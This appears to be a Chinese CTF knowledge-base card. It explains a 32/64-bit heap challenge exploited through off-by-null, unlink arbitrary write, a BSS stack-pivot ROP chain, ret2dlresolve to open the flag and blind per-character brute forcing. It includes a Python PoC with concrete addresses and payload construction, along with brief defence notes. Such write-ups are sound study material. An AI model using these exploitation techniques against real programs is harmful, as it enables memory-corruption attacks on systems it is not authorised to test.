---
id: ctf-pwn-mimic-note-offbynull-unlink-bss-rop-ret2dlresolve-blind-brute
title: 32/64 双子校验堆题：off-by-null → unlink 任意写 → BSS 栈迁移 ROP + ret2dlresolve 打开 flag，盲注逐字符爆破
type: scenario
domain: ctf
path: ctf/pwn
technique: offbynull-unlink-bss-pivot-ret2dlresolve-blind-flag-brute
tags:
- ctf
- pwn
- heap
- off-by-null
- unlink
- ret2dlresolve
- stack-pivot
- blind-brute
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1288
  verified_at: '2026-12-15T05:26:58+08:00'
  notes: 已对照原文 exp 与说明核对 off-by-null→unlink→BSS 栈迁移→ret2dlresolve 盲注逐字符爆破流程；未本机复现。
url: /docs/ctf/pwn/ctf-pwn-mimic-note-offbynull-unlink-bss-rop-ret2dlresolve-blind-brute/
draft: false
kb_aliases:
- off-by-null unlink 任意写
- ret2dlresolve 盲注 flag
- BSS 栈迁移 ROP
- 无泄漏 ret2dlresolve
- mimic 堆题
---

## 一句话结论

一道 32/64 双版本“同输入同结果”校验堆题（菜单 new/delete/show/edit）：edit 有 off-by-null，可构造 fake chunk 触发 unlink 得到任意写；随后用 gadget 把栈迁到 bss 做 ROP，在没有 libc/符号泄漏的情况下用 ret2dlresolve 调 `open("flag")` 并把内容读进内存，与预先写入 note 的候选字符比较形成盲注 oracle，按字符集逐位爆破出 flag。

## 原理

- **off-by-null**：edit 时在 chunk 内容末尾多写一个 `\0`，可改掉下一块 chunk 的 size 低字节（如 0x91 → 0x90 之类），把相邻块伪造出可 free 的假块。
- **unlink 任意写**：在 fake chunk 的 fd/bk 填目标（原文 `p32(0x804a070-0xc)` / `p32(0x804a070-0x8)`），free 触发 `FD->bk=BK; BK->fd=FD` 的 unlink，向目标地址写入指针（如改写全局 note 指针/菜单函数指针）。
  - exp 构造：`fake_chunk = p32(0)+p32(0x91)+p32(0x804a070-0xc)+p32(0x804a070-0x8)`，ljust 0x90，`edit(2, fake_chunk+p32(0x90))` 后 `delete(3)`。
- **BSS 栈迁移 + ROP**：unlink 拿到的任意写先把 ROP 链写到 bss（0x0804a500 附近），再改返回地址/gadget（原文 `rop.dl_resolve_call(bss+0x60, bss+0x180, 0)`，roputils 生成 ret2dlresolve 调用）把栈迁到 bss 执行。
- **ret2dlresolve（无泄漏）**：程序有 show/edit 等输出但拿不到 libc 地址；用 ret2dlresolve 把 `open` 符号解析调用（`dl_resolve_data(bss+0x60, 'open')` + 字符串 "flag"）指向 `bss+0x180` 的数据区，避免依赖 libc 基址。
- **盲注 oracle**：程序对某 note 的值有校验（原文“提前设好一个值，假如不相当的话，就会输出 what are you trying to do?”）。把候选字符写到该 note 再触发 ROP 读 flag 比较：输出长度 >5 或不同即失败；在 `{}_`+大小写+数字+标点字符集上逐位 brute，命中即固定该字符（`brute_flag(idx, q)` + `len(data)>5` 判定）。

## 触发条件

- 堆菜单程序（32 位更友好；有 show 输出/无泄漏）。
- edit 存在 off-by-null 导致可控假块；程序分配/释放序列可控。
- 存在可用的 stack pivot gadget 与可控 bss。
- 存在“比较/条件输出”可作为盲注 oracle。

## 利用步骤

1. new 四块（0x68、0x68、0x94、0xf8 等），按 exp 在 2 号块写 fake chunk（fd/bk 指向 0x804a070-0xc/-0x8）。
2. `delete(3)` 触发 unlink → 任意写（改写全局指针/返回地址）。
3. `new(0x200)` 后在 bss（0x0804a500）布置：ret2dlresolve 调用（roputils `dl_resolve_call(bss+0x60, bss+0x180, 0)`）、`open` 的 dl_resolve_data、字符串 "flag" 及 gadget（`0x804893C` 等）。
4. `edit(2, v+'\0')` 写候选字符；`sl('2\x00'+'a'*6+p32(0x80488DE))` 走菜单/触发 ROP；`show(2)` 取响应。
5. 响应长度/内容判断该字符是否正确（`len(data)>5 → False`），按 charset 循环 brute 每位直到 `}`。

## PoC

```python
# 原文核心（32 位，roputils）
new(0x68); new(0x68); new(0x94); new(0xf8)
fake = p32(0)+p32(0x91)+p32(0x804a070-0xc)+p32(0x804a070-0x8)
edit(2, fake.ljust(0x90, '\0') + p32(0x90))
delete(3)                                    # unlink → 任意写

new(0x200); bss = 0x0804a500
payload  = p32(bss-0x100) + rop.dl_resolve_call(bss+0x60, bss+0x180, 0)
payload += p32(0x8048460)+p32(0x80489F9)+p32(3)+p32(bss+0x300-idx)+p32(idx+1)
payload += p32(0x080489FB)+p32(bss-0x100) + p32(0x804893C)
payload  = payload.ljust(0x60,'\0') + rop.dl_resolve_data(bss+0x60, 'open')
payload  = payload.ljust(0x180,'\0') + 'flag'
edit(3, payload)
edit(2, v + '\0')                            # 写候选字符 v
sl('2\x00'+'a'*6+p32(0x80488DE)); ru('index ?\n'); sl('3\x00'); ru('>> '); show(2)
# len(data) > 5 → False；否则字符正确
```

## 变体与关联

- ret2dlresolve 通用：[[binary-pwn-libc-got-dl-runtime-resolve-onegadget-dlopen]]、[[binary-pwn-libc-got-plt-hijack-full-relro-bypass]]。
- 无泄漏盲注：相关盲注格式串/比较 oracle 卡；[[ctf-pwn-blind-format-string-dump-binary-got-hijack]]。
- 边界：glibc 2.31+ 对 ret2dlresolve 有 `l_addr` 依赖/校验需调整；题目开了 PIE 时 bss 地址需另找；off-by-null 只改一个字节。

## 检测与防御

- 堆题防守方/出题：free 前对 fd/bk 做双向链表完整性检查（glibc safe unlink）、edit 长度严格校验。
- 防御：RELRO/BIND_NOW、ASLR、检查 reloc 完整性（glibc 2.34+ 检查 `l_addr`）。
